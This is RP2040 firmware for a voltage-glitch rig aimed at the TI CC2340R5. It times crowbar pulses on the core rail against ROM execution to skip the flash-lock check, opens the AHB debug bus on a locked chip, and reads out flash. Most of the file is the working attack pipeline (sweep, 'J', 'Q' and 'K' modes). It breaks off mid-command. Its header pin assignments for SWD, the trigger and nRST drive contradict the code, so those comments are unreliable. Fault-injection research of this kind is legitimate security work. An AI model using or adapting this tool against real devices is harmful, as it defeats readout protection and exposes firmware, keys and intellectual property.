// CC2340R5 voltage-glitch + SWD/SACI controller for the RP2040 (Raspberry Pi Pico)
// ---------------------------------------------------------------------------
// The Pico owns the target's power, reset and the crowbar MOSFET gate, AND
// drives SWD directly (bit-banged on GP18/GP19) to bring up the debug port,
// talk to the SACI mailbox and reach the AHB-AP. The 250 MHz DMA->PIO
// wavetable pulse engine gives 4 ns/sample, deterministic glitch timing
// (jitter = 1 PIO cycle).
//
// Division of labour:
//   Power/reset/glitch : GP20 supply, GP17 nRST, GP16 crowbar gate. Generates
//                        t0 (nRST release) and plays the glitch wavetable with
//                        4 ns resolution relative to t0.
//   SWD/SACI/AHB-AP    : bit-banged on GP18 (SWCLK) / GP19 (SWDIO). Brings the
//                        DP up (dormant wake-up), arms SACI over SEC-AP RSTCTL,
//                        runs the read-only probes and reads the AHB-AP. No PC
//                        debugger is required for readout.
//
// Wiring (GP numbers, not header pin numbers):
//   GP16 -> gate of the crowbar MOSFET shorting the target VDDD core rail
//           (pin 28 / D5, 1.28 V). '1' = gate high = rail pulled to GND = glitch.
//   GP17 -> target RESETN (active low), push-pull.
//   GP20 -> enable of the target supply switch (see POWER_ON_LEVEL below).
//   GP16 -> target SWCLK.    GP17 -> target SWDIO.
//   GP18 -> scope/LA trigger: high for the whole t0..end-of-wavetable window.
//   GP10 <- target DIO24 (char-app trigger input).
//   GND  -> common ground with the target.
//
// If a J-Link is attached in parallel for comparison, leave its RESET pin
// DISCONNECTED - the Pico owns nRST so the glitch timing stays deterministic.
//
// Timebase: sys clock 250 MHz, PIO clkdiv 1 => 1 sample = 4 ns.
//   wavetable = GLITCH_BUFFER_SIZE words * 32 samples = 320000 samples = 1.28 ms.
//   Static estimate for Site 1: glitch window ~45 us after boot-code start
//   (~11250 samples); sweep around it. Two Site-1 branches are ~1.5 us apart
//   (~375 samples) -> a two-pulse table.
// ---------------------------------------------------------------------------
#include <string.h>
#include <stdio.h>
#include "pico/stdlib.h"
#include "pico/multicore.h"
#include "hardware/dma.h"
#include "hardware/sync.h"
#include "hardware/clocks.h"
#include "pio_serialiser.pio.h"
#include "swd.h"
#include "saci.h"
#include "ahb.h"

// ---- pin map (GP numbers) --------------------------------------------------
#define GLITCH_PIN   16   // MOSFET gate, active-high crowbar on target VDDD
#define NRST_PIN     17   // target RESETN, active low
#define POWER_PIN    20   // target supply switch enable
#define TRIG_IN      10   // external trigger input from target DIO24 (char app)
// SWD is on GP18 (SWCLK) / GP19 (SWDIO) — see swd.h. Scope-sync is on GP21 so
// the Pico can run SWD and glitch on the same shot without any pin collisions.
#define TRIGGER_PIN  21   // scope sync, high during t0..end of wavetable
const uint LED_PIN = PICO_DEFAULT_LED_PIN;

// ---- polarity (flip to match your board) -----------------------------------
// POWER_ON_LEVEL: level on GP20 that powers the target. 1 for a high-side
// enable (active-high load switch); set to 0 for an active-low enable.
#define POWER_ON_LEVEL   1
// nRST is active low: asserted(held in reset) = 0, released(run) = 1.
#define NRST_ASSERT      0
#define NRST_RELEASE     1

// send one bit every PIO_SERIAL_CLKDIV PIO clocks (1 => 4 ns/sample @250 MHz)
#define PIO_SERIAL_CLKDIV 1.f

// glitch buffer: every word is 32 samples. 10000 words => 1.28 ms window.
#define GLITCH_BUFFER_SIZE (10000)

int      dma_chan;
// last word is always 0 so the MOSFET gate is pulled low again after the table
static uint32_t wavetable[GLITCH_BUFFER_SIZE + 1] = {0};
// how many words to actually stream per fire (just past the last pulse) so a
// shot takes ~(last_pulse) not the full 1.28 ms. Updated by 'P'.
static uint32_t dma_words = GLITCH_BUFFER_SIZE + 1;

// ---- target timing, microseconds (host-tunable via 'T') --------------------
static uint32_t reset_assert_us = 10;    // min RESETN low time before release
static uint32_t power_off_us    = 2000;  // supply-off time for a POR (PMU_01 recovery: must dip VDDS < 1.0 V)
static uint32_t power_on_us     = 2000;  // supply+HFOSC settle after power-on

// ---------------------------------------------------------------------------
// wavetable helpers. Bit layout matches the PIO (shift-left, MSB-first):
//   sample t -> word t/32, bit (31 - t%32). '1' => glitch active at sample t.
static inline void wavetable_zero_fast() {
    memset(wavetable, 0, GLITCH_BUFFER_SIZE * sizeof(uint32_t));
}
static void wavetable_add_pulse(uint32_t offset, uint32_t width, uint32_t *max_word) {
    uint32_t cap = (uint32_t)GLITCH_BUFFER_SIZE * 32u;
    uint32_t end = offset + width;
    if (end > cap) end = cap;
    for (uint32_t t = offset; t < end; t++) {
        wavetable[t >> 5] |= (1u << (31 - (t & 31)));
        uint32_t w = t >> 5;
        if (w + 1 > *max_word) *max_word = w + 1;
    }
}

static inline uint8_t read_blocking_byte() {
    int r = getchar_timeout_us(0);
    while (r < 0) r = getchar_timeout_us(0);
    return (uint8_t)r;
}
static inline uint32_t read_be32() {
    uint32_t v = 0;
    for (int b = 0; b < 4; b++) v = (v << 8) | read_blocking_byte();
    return v;
}
static inline uint16_t read_be16() {
    uint16_t v = 0;
    for (int b = 0; b < 2; b++) v = (v << 8) | read_blocking_byte();
    return v;
}

// ---- GPIO convenience ------------------------------------------------------
static inline void power_on(void)     { gpio_put(POWER_PIN, POWER_ON_LEVEL); }
static inline void power_off(void)    { gpio_put(POWER_PIN, !POWER_ON_LEVEL); }
// nRST is OPEN-DRAIN (RP2040 has no HW OD; emulated via direction toggle). The
// output latch is held at 0, so making the pin an OUTPUT drives it low (assert),
// and making it an INPUT releases it to high-Z where the target's RESETN pull-up
// (and a weak internal pull-up) raise it. This lets the J-Link RESET pin share
// the nRST net with no push-pull contention.
static inline void nrst_assert(void)  { gpio_set_dir(NRST_PIN, GPIO_OUT); }  // latch=0 -> low
static inline void nrst_release(void) { gpio_set_dir(NRST_PIN, GPIO_IN);  }  // high-Z (pulled up)
static inline void trig(bool hi)      { gpio_put(TRIGGER_PIN, hi); }

// ---------------------------------------------------------------------------
void initial_setup_dma() {
    uint offset = pio_add_program(pio0, &pio_serialiser_program);
    pio_serialiser_program_init(pio0, 0, offset, GLITCH_PIN, PIO_SERIAL_CLKDIV);

    dma_chan = dma_claim_unused_channel(true);
    dma_channel_config c = dma_channel_get_default_config(dma_chan);
    channel_config_set_transfer_data_size(&c, DMA_SIZE_32);
    channel_config_set_read_increment(&c, true);
    channel_config_set_dreq(&c, DREQ_PIO0_TX0);
    dma_channel_configure(dma_chan, &c,
        &pio0_hw->txf[0],       // write: PIO0 SM0 TX FIFO
        NULL,                   // read addr set per fire
        GLITCH_BUFFER_SIZE + 1, // count overridden per fire
        false);                 // don't start yet
}

// arm the DMA to stream `dma_words` from the wavetable on the next start
static inline void prepare_dma() {
    dma_channel_wait_for_finish_blocking(dma_chan);
    dma_channel_set_read_addr(dma_chan, wavetable, false);
    dma_channel_set_trans_count(dma_chan, dma_words, false);
}

// One attempt, t0 = nRST release. Power is assumed already on unless
// `power_cycle` is set (then a full POR is done first, for PMU_01 recovery or
// to clear a hung prior attempt). Leaves the target POWERED and RUNNING with
// the glitch line low so the PC's J-Link can attach read-only and classify.
static void fire_reset_referenced(bool power_cycle) {
    prepare_dma();
    uint32_t isr = save_and_disable_interrupts();

    nrst_assert();                         // hold the core in reset first
    if (power_cycle) {
        power_off();
        busy_wait_us(power_off_us);
        power_on();
        busy_wait_us(power_on_us);         // supply + HFOSC settle
    }
    busy_wait_us(reset_assert_us);         // min reset-low time

    // ---- t0: boot restarts here; wavetable sample 0 starts here ----
    trig(true);
    nrst_release();
    dma_channel_start(dma_chan);           // ~2 PIO cycles after the edge (fixed)
    dma_channel_wait_for_finish_blocking(dma_chan);
    trig(false);
    // -----------------------------------------------------------------

    restore_interrupts(isr);               // leave powered, running, glitch low
}

// ---------------------------------------------------------------------------
void core1_entry() {
    gpio_init(LED_PIN);     gpio_set_dir(LED_PIN, GPIO_OUT);
    gpio_init(TRIGGER_PIN); gpio_set_dir(TRIGGER_PIN, GPIO_OUT); gpio_put(TRIGGER_PIN, 0);
    gpio_init(TRIG_IN);     gpio_set_dir(TRIG_IN, GPIO_IN); gpio_pull_down(TRIG_IN);

    gpio_init(POWER_PIN);   gpio_set_dir(POWER_PIN, GPIO_OUT);
    gpio_set_drive_strength(POWER_PIN, GPIO_DRIVE_STRENGTH_12MA);
    gpio_set_slew_rate(POWER_PIN, GPIO_SLEW_RATE_FAST);

    // nRST open-drain: latch held 0, start RELEASED (high-Z, pulled up).
    gpio_init(NRST_PIN);
    gpio_put(NRST_PIN, 0);              // output latch always 0 (drives low only when OUT)
    gpio_pull_up(NRST_PIN);            // weak assist so it floats high if no external pull-up
    gpio_set_dir(NRST_PIN, GPIO_IN);   // released

    initial_setup_dma();                   // claims GP16 for PIO, idles low

    // safe start: target powered, out of reset, glitch low (ready for J-Link)
    nrst_assert();
    power_on();
    busy_wait_us(power_on_us);
    nrst_release();

    while (true) {
        int c = getchar_timeout_us(0);
        if (c < 0) continue;
        gpio_put(LED_PIN, 1);
        switch (c) {

        case 'v':   // version / ping
            printf("CC2340-glitcher v1 clk=250MHz samp=4ns buf=%d.", GLITCH_BUFFER_SIZE);
            break;

        case 's':   // glitch buffer size (words)
            printf("%d.", GLITCH_BUFFER_SIZE);
            break;

        case 'w': { // SWD SWCLK half-period padding (speed). arg: n(2B BE).
                    // 0 = fastest bit-bang; ~4000 ≈ the old 10 kHz capture speed.
            uint16_t n = read_be16();
            swd_set_half_delay(n);
            printf("w%u.", (unsigned)n);
            break;
        }

        case 'y': { // SWD reliability probe for PIO tuning. args: clkdiv16(2B BE),
                    //   ntrials(2B BE). Sets the PIO clkdiv (clkdiv = cd16/16, 0 =
                    //   keep), brings up the DP, then reads DPIDR ntrials times and
                    //   reports how many matched 0x6BA02477. Host --tune-swd-pio
                    //   sweeps this to find the fastest stable clkdiv.
            uint16_t cd16 = read_be16();
            uint16_t n    = read_be16();
            if (n == 0) n = 1;
            if (cd16) swd_pio_set_clkdiv((float)cd16 / 16.0f);
            int br = swd_dp_bringup();
            uint32_t last = 0; unsigned ok = 0;
            if (br == SWD_OK) {
                for (unsigned i = 0; i < n; i++) {
                    uint32_t id = 0;
                    if (swd_read_idcode(&id) == SWD_OK && id == 0x6BA02477u) ok++;
                    last = id;
                }
            }
            printf("y%u/%u IDCODE=%08lX BR=%d CD=%u.",
                   ok, (unsigned)n, (unsigned long)last, br, (unsigned)cd16);
            break;
        }

        case 'b': { // SWD bring-up settle (ms) before the first IDCODE. arg: ms(2B BE).
                    // Default 1000; lower it for fast sweeps (target pre-settled).
            uint16_t ms = read_be16();
            swd_set_bringup_ms(ms);
            printf("b%u.", (unsigned)ms);
            break;
        }

        case 'p': { // Select SWD transport. args: mode(1B: 0=bit-bang, 1=PIO),
                    //   cd(2B BE): PIO clkdiv*16 (0 = keep current). PIO bit rate
                    //   ~= 250MHz / (5 * clkdiv). Bit-bang is the default.
            uint8_t  mode = read_blocking_byte();
            uint16_t cd   = read_be16();
            if (cd) swd_pio_set_clkdiv((float)cd / 16.0f);
            swd_set_transport(mode ? SWD_TRANSPORT_PIO : SWD_TRANSPORT_BITBANG);
            printf("p%d.", swd_get_transport());
            break;
        }

        case 'P': { // set pulses: n(1B) + n*[offset(4B BE) width(2B BE)], in SAMPLES
            uint8_t n = read_blocking_byte();
            wavetable_zero_fast();
            uint32_t max_word = 0;
            for (uint8_t i = 0; i < n; i++) {
                uint32_t off = read_be32();
                uint32_t w   = read_be16();
                wavetable_add_pulse(off, w, &max_word);
            }
            // stream one guard word past the last pulse (and the trailing 0)
            dma_words = (max_word == 0) ? 1 : (max_word + 1);
            if (dma_words > GLITCH_BUFFER_SIZE + 1) dma_words = GLITCH_BUFFER_SIZE + 1;
            printf("P.");
            break;
        }

        case 'T': { // timings (us, 4B BE each): reset_assert, power_off, power_on
            reset_assert_us = read_be32();
            power_off_us    = read_be32();
            power_on_us     = read_be32();
            printf("T.");
            break;
        }

        case 'F': { // FIRE one attempt. arg: flags(1B) bit0 = power-cycle first.
            uint8_t flags = read_blocking_byte();
            fire_reset_referenced(flags & 0x01);
            printf("F.");
            break;
        }

        case 'R':   // reset pulse only (no glitch); leaves target running
            { uint32_t isr = save_and_disable_interrupts();
              nrst_assert(); busy_wait_us(reset_assert_us); nrst_release();
              restore_interrupts(isr); }
            printf("R.");
            break;

        case 'C':   // power-cycle / POR recovery; leaves target running
            { uint32_t isr = save_and_disable_interrupts();
              nrst_assert();
              power_off(); busy_wait_us(power_off_us);
              power_on();  busy_wait_us(power_on_us);
              busy_wait_us(reset_assert_us); nrst_release();
              restore_interrupts(isr); }
            printf("C.");
            break;

        case 'I':   // idle / hands-off: powered, running, glitch low (for J-Link)
            power_on(); nrst_release(); trig(false);
            printf("I.");
            break;

        case 'O':   // target OFF (power down, hold in reset)
            nrst_assert(); power_off();
            printf("O.");
            break;

        case 'X': { // SCOPE TEST: power on, pulse GP16 at 50 Hz (20 ms period).
                    // Drives GP16 DIRECTLY (SIO), bypassing the PIO/DMA glitch
                    // engine, so you can verify on a DSO whether the crowbar
                    // MOSFET actually pulls VDDD down - isolates HW from the
                    // glitch path. GP16 pulses as the scope trigger.
                    // args: width_us(2B BE) high time; nreps(2B BE, 0 = until a byte arrives).
            uint16_t width_us = read_be16();
            uint16_t nreps    = read_be16();
            const uint32_t period_us = 20000;            // 50 Hz
            if (width_us == 0) width_us = 10;
            if (width_us >= period_us) width_us = period_us / 2;
            power_on(); nrst_release();
            // reclaim GP16 from the PIO for direct drive
            gpio_set_function(GLITCH_PIN, GPIO_FUNC_SIO);
            gpio_set_dir(GLITCH_PIN, GPIO_OUT);
            gpio_put(GLITCH_PIN, 0);
            bool forever = (nreps == 0);
            uint32_t done = 0;
            while (forever || done < nreps) {
                trig(true);  gpio_put(GLITCH_PIN, 1);
                busy_wait_us(width_us);
                gpio_put(GLITCH_PIN, 0); trig(false);
                busy_wait_us(period_us - width_us);
                done++;
                if (getchar_timeout_us(0) >= 0) break;   // any byte stops it
            }
            gpio_put(GLITCH_PIN, 0);
            gpio_set_function(GLITCH_PIN, GPIO_FUNC_PIO0); // hand GP16 back to the glitch engine
            printf("X.");
            break;
        }

        case 'M': { // monitor TRIG_IN (GP10 <- target DIO24) ~100 ms: count edges,
                    // report final level. Tells us if the char app is FREE-RUNNING
                    // (toggling DIO24) with NO J-Link involved. Reply: "M<edges>,<lvl>."
            uint32_t edges = 0; int last = gpio_get(TRIG_IN);
            absolute_time_t end = make_timeout_time_ms(100);
            while (!time_reached(end)) {
                int v = gpio_get(TRIG_IN);
                if (v != last) { edges++; last = v; }
            }
            printf("M%lu,%d.", (unsigned long)edges, gpio_get(TRIG_IN));
            break;
        }

        case 'E': { // fire the glitch wavetable on the next TRIG_IN rising edge
                    // (sample 0 = the edge). arg: timeout_ms(2B BE, 0 => 1000).
                    // Reply "E." on fire, "Et." on timeout.
            uint16_t tmo = read_be16(); if (!tmo) tmo = 1000;
            prepare_dma();
            absolute_time_t dl = make_timeout_time_ms(tmo);
            bool ok = true;
            while (gpio_get(TRIG_IN)) { if (time_reached(dl)) { ok = false; break; } } // wait low
            uint32_t isr = save_and_disable_interrupts();
            if (ok) {
                while (!gpio_get(TRIG_IN)) { if (time_reached(dl)) { ok = false; break; } } // rising edge
                if (ok) {
                    trig(true);
                    dma_channel_start(dma_chan);
                    dma_channel_wait_for_finish_blocking(dma_chan);
                    trig(false);
                }
            }
            restore_interrupts(isr);
            printf(ok ? "E." : "Et.");
            break;
        }

        case 'S': { // CHARAPP 2D sweep with per-combo repeats.
                    //   Loop order: outer = offset, middle = width, inner = repeat.
                    //   For each shot:
                    //     POR target; wait settle_ms; wait TRIG_IN rising edge; fire
                    //     wavetable (one pulse at offset, width samples wide); wait
                    //     TRIG_IN falling edge; emit "S<off:8hex><w:4hex><flags:2hex>.";
                    //     wait for host 'K' ACK; next shot.
                    // Flags: bit0 = fired on rising edge, bit1 = saw falling edge.
                    // args (BE): off_min(4B) off_max(4B) off_step(4B)
                    //            w_min(2B) w_max(2B) w_step(2B)
                    //            settle_ms(2B) edge_timeout_ms(2B) repeats(2B).
            uint32_t off_min          = read_be32();
            uint32_t off_max          = read_be32();
            uint32_t off_step         = read_be32();
            uint16_t w_min            = read_be16();
            uint16_t w_max            = read_be16();
            uint16_t w_step           = read_be16();
            uint16_t settle_ms        = read_be16();
            uint16_t edge_timeout_ms  = read_be16();
            uint16_t repeats          = read_be16();
            if (off_step == 0) off_step = 1;
            if (w_step == 0)   w_step   = 1;
            if (repeats == 0)  repeats  = 1;
            if (edge_timeout_ms == 0) edge_timeout_ms = 500;

            bool aborted = false;
            for (uint32_t off = off_min; off <= off_max && !aborted; off += off_step) {
                for (uint32_t w = w_min; w <= (uint32_t)w_max && !aborted; w += w_step)
                for (uint16_t rep = 0; rep < repeats; rep++) {
                    // POR so each shot starts from a known boot state.
                    {
                        uint32_t isr = save_and_disable_interrupts();
                        nrst_assert();
                        power_off();
                        busy_wait_us(power_off_us);
                        power_on();
                        busy_wait_us(power_on_us);
                        busy_wait_us(reset_assert_us);
                        nrst_release();
                        restore_interrupts(isr);
                    }
                    busy_wait_ms(settle_ms);          // charapp boots into mainThread

                    // Build wavetable: one pulse (offset, w) samples.
                    wavetable_zero_fast();
                    uint32_t max_word = 0;
                    wavetable_add_pulse(off, w, &max_word);
                    dma_words = (max_word == 0) ? 1 : (max_word + 1);
                    if (dma_words > GLITCH_BUFFER_SIZE + 1) dma_words = GLITCH_BUFFER_SIZE + 1;
                    prepare_dma();

                    bool fired = false;
                    bool fell  = false;

                    // Sync: wait for TRIG_IN low (handles mid-pulse arm).
                    absolute_time_t dl = make_timeout_time_ms(edge_timeout_ms);
                    bool timed_out = false;
                    while (gpio_get(TRIG_IN)) {
                        if (time_reached(dl)) { timed_out = true; break; }
                    }

                    if (!timed_out) {
                        uint32_t isr = save_and_disable_interrupts();
                        dl = make_timeout_time_ms(edge_timeout_ms);
                        while (!gpio_get(TRIG_IN)) {
                            if (time_reached(dl)) { timed_out = true; break; }
                        }
                        if (!timed_out) {
                            trig(true);
                            dma_channel_start(dma_chan);
                            dma_channel_wait_for_finish_blocking(dma_chan);
                            trig(false);
                            fired = true;
                        }
                        restore_interrupts(isr);
                    }

                    if (fired) {
                        // Wait for charapp to finish the counter loop and drop DIO24.
                        dl = make_timeout_time_ms(edge_timeout_ms);
                        while (gpio_get(TRIG_IN)) {
                            if (time_reached(dl)) break;
                        }
                        fell = !gpio_get(TRIG_IN);
                    }

                    uint8_t flags = (fired ? 1u : 0u) | (fell ? 2u : 0u);
                    printf("S%08lX%04X%02X.",
                           (unsigned long)off,
                           (unsigned)(w & 0xFFFFu),
                           (unsigned)flags);
                    fflush(stdout);

                    // Host reads g_result then ACKs with 'K'. 10 s is generous
                    // even for a DP re-bring-up + slow JLink.
                    int ack = getchar_timeout_us(10 * 1000 * 1000);
                    if (ack != 'K') { aborted = true; break; }
                }
            }
            printf("D.");
            fflush(stdout);
            break;
        }

        case 'Y': { // PIO-PATH glitch repeated at ~50 Hz using the current 'P'
                    // wavetable (does NOT reset the target). Lets you scope GP16
                    // + VDDD and compare the real PIO/DMA drive against the SIO
                    // 'X' test - confirms the fire path actually reaches the gate.
                    // arg: nreps(2B BE, 0 = until a byte arrives).
            uint16_t nreps = read_be16();
            power_on(); nrst_release();
            bool forever = (nreps == 0);
            uint32_t done = 0;
            while (forever || done < nreps) {
                prepare_dma();
                trig(true);
                dma_channel_start(dma_chan);
                dma_channel_wait_for_finish_blocking(dma_chan);
                trig(false);
                done++;
                busy_wait_us(20000);                     // ~50 Hz
                if (getchar_timeout_us(0) >= 0) break;    // any byte stops it
            }
            printf("Y.");
            break;
        }

        case 'Z': { // SACI read-only probe suite over Pico-driven SWD
                    //         (GP18=SWCLK, GP19=SWDIO). Does NOT power-cycle the
                    //         target — expects it running, brings the DP up, arms
                    //         SACI via SEC-AP RSTCTL=0x5C, then runs saci_probe.py
                    //         probes 1-5 (NOP, GET_DIE_ID, REQ_PWD_ID,
                    //         GET_CCFG_USER_REC, VERIFY_MAIN blank sector 0) and
                    //         prints each result. All read-only, repeatable.
                    //         'B' = full blank-map sweep, 'G' = TOOLS_CLIENT,
                    //         'A' = AHB-AP probe.
            printf("Z ");

            // Bring up the DP first so we can print IDCODE even if saci_arm()
            // later fails at a different step (helps diagnose which stage
            // broke). saci_arm() does its own bringup too; that's a few
            // redundant line resets but far cheaper than losing diagnostics.
            int dpr = swd_dp_bringup();
            if (dpr == SWD_OK) {
                uint32_t idcode = 0;
                swd_read_idcode(&idcode);
                printf("IDCODE=%08lX ", (unsigned long)idcode);
            } else {
                printf("DP1=FAIL(%d) ", dpr);
            }

            int r = saci_arm();
            if (r != SACI_OK) { printf("ARM=FAIL(%d).", r); break; }
            printf("ARM=OK ");

            uint32_t hdr, data[32];
            int wc = 0;

            // Probe 1 - NOP sanity.
            r = saci_cmd(SACI_HDR_NOP, NULL, 0, &hdr, NULL, 0, &wc);
            if (r != SACI_OK) { printf("NOP=FAIL(%d).", r); break; }
            printf("NOP=%02X ", saci_hdr_result(hdr));

            // Probe 2 - GET_DIE_ID (4 words).
            r = saci_cmd(SACI_HDR_GET_DIE_ID, NULL, 0, &hdr, data, 4, &wc);
            if (r == SACI_OK) {
                printf("DIE=%02X/%d:", saci_hdr_result(hdr), wc);
                for (int i = 0; i < wc && i < 4; i++)
                    printf("%08lX", (unsigned long)data[i]);
                printf(" ");
            } else {
                printf("DIE=FAIL(%d) ", r);
            }

            // Probe 3 - REQ_PWD_ID (reads CCFG authorization). result 0x00/wc0
            // = OPEN, 0x00/wc2 = PASSWORD (pwdId follows), 0x86 = FORBID.
            r = saci_cmd(SACI_HDR_REQ_PWD_ID, NULL, 0, &hdr, data, 2, &wc);
            if (r == SACI_OK) {
                printf("PWD=%02X/%d", saci_hdr_result(hdr), wc);
                for (int i = 0; i < wc && i < 2; i++)
                    printf(":%08lX", (unsigned long)data[i]);
                printf(" ");
            } else {
                printf("PWD=FAIL(%d) ", r);
            }

            // Probe 4 - GET_CCFG_USER_REC (up to 128 bytes = 32 words).
            r = saci_cmd(SACI_HDR_GET_CCFG_UREC, NULL, 0, &hdr, data, 32, &wc);
            if (r == SACI_OK) {
                printf("CCFG=%02X/%d:", saci_hdr_result(hdr), wc);
                for (int i = 0; i < wc && i < 32; i++)
                    printf("%08lX", (unsigned long)data[i]);
                printf(" ");
            } else {
                printf("CCFG=FAIL(%d) ", r);
            }

            // Probe 5 - VERIFY_MAIN blank-check on sector 0 (read-only).
            // 0x00 blank, 0x89 not blank (allowFlashVerify open), 0x86 denied.
            printf("VBLK0=%02X.", saci_verify_blank(0x00000000) & 0xFF);
            break;
        }

        case 'Q': { // STAGE 2: Path-2 shot. POR the target, settle, bring up
                    // SWD, arm SACI, send TOOLS_CLIENT (0x17). As soon as the
                    // response-ready bit flips, hand the glitch DMA a fixed
                    // offset/width and fire. Reports the SACI header, whether
                    // the glitch fired, and the AHB-AP IDR (non-zero IDR after
                    // the shot means the glitch opened AHB-AP — Path 2 landed).
                    //
                    // args (BE): offset(4B samples) width(2B samples) settle_ms(2B).
            uint32_t offset_s = read_be32();
            uint16_t width_s  = read_be16();
            uint16_t set_ms   = read_be16();

            // POR
            {
                uint32_t isr = save_and_disable_interrupts();
                nrst_assert(); power_off();
                busy_wait_us(power_off_us);
                power_on();  busy_wait_us(power_on_us);
                busy_wait_us(reset_assert_us);
                nrst_release();
                restore_interrupts(isr);
            }
            busy_wait_ms(set_ms);

            printf("Q ");
            int r = swd_dp_bringup();
            if (r != SWD_OK) { printf("DP=FAIL(%d).", r); break; }
            r = saci_arm();
            if (r != SACI_OK) { printf("ARM=FAIL(%d).", r); break; }

            // Prep the glitch wavetable.
            wavetable_zero_fast();
            uint32_t max_word = 0;
            wavetable_add_pulse(offset_s, (uint32_t)width_s, &max_word);
            dma_words = (max_word == 0) ? 1 : (max_word + 1);
            if (dma_words > GLITCH_BUFFER_SIZE + 1) dma_words = GLITCH_BUFFER_SIZE + 1;
            prepare_dma();

            // Send TOOLS_CLIENT header via saci_cmd(), which waits for the
            // mailbox response (= ROM has committed case 0x17 and is about
            // to return from SACI_ProcessCommand). That response-read is
            // Anchor B from the RE write-up.
            uint32_t hdr = 0;
            int wc = 0;
            uint32_t rdata[2];
            int sr = saci_cmd(saci_mk_hdr(SACI_CMD_TOOLS_CLIENT, 0, 0),
                              NULL, 0, &hdr, rdata, 2, &wc);
            printf("HDR=%08lX(%d) ", (unsigned long)hdr, sr);

            // Fire wavetable as soon as we have the response. At bit-bang
            // SWD speed the 7 µs window to the LDR at 0x0f000c9a has likely
            // already passed by now, so this is a coarse "best effort" shot
            // meant to verify the data path; real timing will need faster
            // SWD (PIO variant).
            uint32_t isr = save_and_disable_interrupts();
            trig(true);
            dma_channel_start(dma_chan);
            dma_channel_wait_for_finish_blocking(dma_chan);
            trig(false);
            restore_interrupts(isr);

            // If FLBLCK stayed 0 and the TOOLS mainloop is running, the
            // AHB-AP comes up and its IDR reads back non-zero. On a locked
            // chip without the glitch landing, the AHB-AP IDR is 0.
            if (swd_dp_write(DP_SELECT, 0x000000F0u) == SWD_OK) {
                uint32_t idr = 0;
                int ir = swd_ap_read(3, &idr);
                printf("IDR=%08lX(%d)", (unsigned long)idr, ir);
            } else {
                printf("IDR=SEL_FAIL");
            }
            printf(".");
            break;
        }

        case 'J': { // FULL GLITCH PIPELINE (fire-on-detect). One shot:
                    //   POR -> SWD connect -> enter SACI -> arm wavetable ->
                    //   send TOOLS_CLIENT -> fire the glitch the INSTANT the
                    //   mailbox response-ready bit flips -> probe AHB-AP ->
                    //   read flash word 0 to confirm the bus is open.
                    //   On OPEN=1 the host dumps flash + CCFG via 'L'.
                    // args (BE): offset(4B samples) width(2B samples) settle_ms(2B).
            uint32_t offset_s = read_be32();
            uint16_t width_s  = read_be16();
            uint16_t set_ms   = read_be16();
            printf("J ");

            // 1) POR the target.
            {
                uint32_t isr = save_and_disable_interrupts();
                nrst_assert(); power_off();
                busy_wait_us(power_off_us);
                power_on();  busy_wait_us(power_on_us);
                busy_wait_us(reset_assert_us);
                nrst_release();
                restore_interrupts(isr);
            }
            busy_wait_ms(set_ms);

            // 2) SWD init + connect.
            int r = swd_dp_bringup();
            if (r != SWD_OK) { printf("DP=FAIL(%d).", r); break; }

            // 3) Enter SACI (leaves the mailbox bank selected).
            r = saci_arm();
            if (r != SACI_OK) { printf("ARM=FAIL(%d).", r); break; }

            // 4) Build + arm the glitch wavetable at the host's offset/width.
            wavetable_zero_fast();
            uint32_t max_word = 0;
            wavetable_add_pulse(offset_s, (uint32_t)width_s, &max_word);
            dma_words = (max_word == 0) ? 1 : (max_word + 1);
            if (dma_words > GLITCH_BUFFER_SIZE + 1) dma_words = GLITCH_BUFFER_SIZE + 1;
            prepare_dma();

            // 5) Send TOOLS_CLIENT (0x17) header, do NOT wait for the response.
            r = saci_send_hdr(SACI_HDR_TOOLS_CLIENT);
            if (r != SACI_OK) { printf("TX=FAIL(%d).", r); break; }

            // 6) Tight poll of the mailbox RX-ready bit; fire the glitch the
            //    instant it flips (Anchor B). The wavetable's own offset places
            //    the pulse the requested number of samples after this moment.
            bool fired = false;
            {
                uint32_t isr = save_and_disable_interrupts();
                for (uint32_t i = 0; i < 200000u; i++) {
                    int rr = saci_rx_ready();
                    if (rr < 0) break;              // SWD error
                    if (rr == 1) {
                        trig(true);
                        dma_channel_start(dma_chan);
                        fired = true;
                        break;
                    }
                }
                if (fired) {
                    dma_channel_wait_for_finish_blocking(dma_chan);
                    trig(false);
                }
                restore_interrupts(isr);
            }
            printf("FIRE=%d ", fired ? 1 : 0);

            // 7) Probe the AHB-AP: non-zero IDR => the memory bus came up.
            uint32_t idr = 0;
            int ir = ahb_read_idr(&idr);
            printf("IDR=%08lX(%d) ", (unsigned long)idr, ir);

            // 8) Confirm with an actual flash read at 0x0 (the vector-table SP).
            //    OPEN requires a non-zero, non-0xFFFFFFFF word back.
            uint32_t w0 = 0xFFFFFFFFu;
            int fr = ahb_read32(0x00000000u, &w0);
            bool open = (ir == SWD_OK && idr != 0 &&
                         fr == SWD_OK && w0 != 0 && w0 != 0xFFFFFFFFu);
            printf("FLASH0=%08lX(%d) OPEN=%d.", (unsigned long)w0, fr, open ? 1 : 0);
            break;
        }

        case 'K': { // SEND-ANCHORED GLITCH PIPELINE. Identical to 'J' except the
                    //   glitch is anchored to OUR OWN 0x17 send -- a jitter-free,
                    //   Pico-emitted SWD edge -- instead of the RX-ready poll (which
                    //   quantises to a whole AP read, ~us, smearing the ~40 ns LDR
                    //   window). saci_send_hdr_anchored() sends TOOLS_CLIENT and
                    //   returns the instant the mailbox shows the ROM consumed it;
                    //   the wavetable's own offset then places the pulse the requested
                    //   samples later, dead-reckoned through the deterministic ROM
                    //   path to the FLBLCK ldr at 0x0f000c9a. Use a ROM-cycle-derived
                    //   offset here, NOT the response-anchored 'J' offset.
                    // args (BE): offset(4B samples) width(2B samples) settle_ms(2B).
            uint32_t offset_s = read_be32();
            uint16_t width_s  = read_be16();
            uint16_t set_ms   = read_be16();
            printf("K ");

            // 1) POR the target.
            {
                uint32_t isr = save_and_disable_interrupts();
                nrst_assert(); power_off();
                busy_wait_us(power_off_us);
                power_on();  busy_wait_us(power_on_us);
                busy_wait_us(reset_assert_us);
                nrst_release();
                restore_interrupts(isr);
            }
            busy_wait_ms(set_ms);

            // 2) SWD init + connect.
            int r = swd_dp_bringup();
            if (r != SWD_OK) { printf("DP=FAIL(%d).", r); break; }

            // 3) Enter SACI (leaves the mailbox bank selected).
            r = saci_arm();
            if (r != SACI_OK) { printf("ARM=FAIL(%d).", r); break; }

            // 4) Build + arm the glitch wavetable at the host's offset/width.
            wavetable_zero_fast();
            uint32_t max_word = 0;
            wavetable_add_pulse(offset_s, (uint32_t)width_s, &max_word);
            dma_words = (max_word == 0) ? 1 : (max_word + 1);
